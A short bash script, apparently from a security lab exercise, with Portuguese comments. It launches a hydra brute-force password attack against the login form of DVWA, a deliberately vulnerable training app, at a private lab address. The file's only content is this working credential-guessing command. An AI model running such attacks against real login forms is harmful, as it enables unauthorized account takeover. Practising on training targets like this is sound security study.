#!/bin/bash
# Script para ataque de força bruta no formulário DVWA
echo "Iniciando ataque Web (DVWA)..."
hydra -l admin -P wordlists/passwords.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
